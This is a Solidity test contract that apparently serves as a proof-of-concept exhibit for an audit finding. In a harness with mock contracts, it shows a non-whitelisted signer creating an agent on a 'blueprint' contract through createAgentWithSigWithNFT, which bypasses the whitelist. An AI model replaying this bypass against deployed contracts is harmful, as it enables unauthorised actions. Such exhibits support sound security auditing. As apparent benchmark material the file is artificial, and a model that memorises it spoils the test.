// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L01_r1 is ExhibitHarness {
    function _prepare() private returns (bytes memory data, address signer) {
        uint256 pk = 0xA11CE;
        signer = vm.addr(pk);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);

        bytes32 pid = bytes32(uint256(0x123456789));
        string memory proposal = "proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        data = abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector,
            pid,
            proposal,
            address(0),
            serverURL,
            sig,
            uint256(1)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        (bytes memory data, address signer) = _prepare();
        _attacker(signer);

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertFalse(blueprint.isWhitelistUser(signer), "signer should not be whitelisted");
        assertTrue(blueprint.getLatestDeploymentRequestID(signer) != bytes32(0), "agent not created");
    }
}
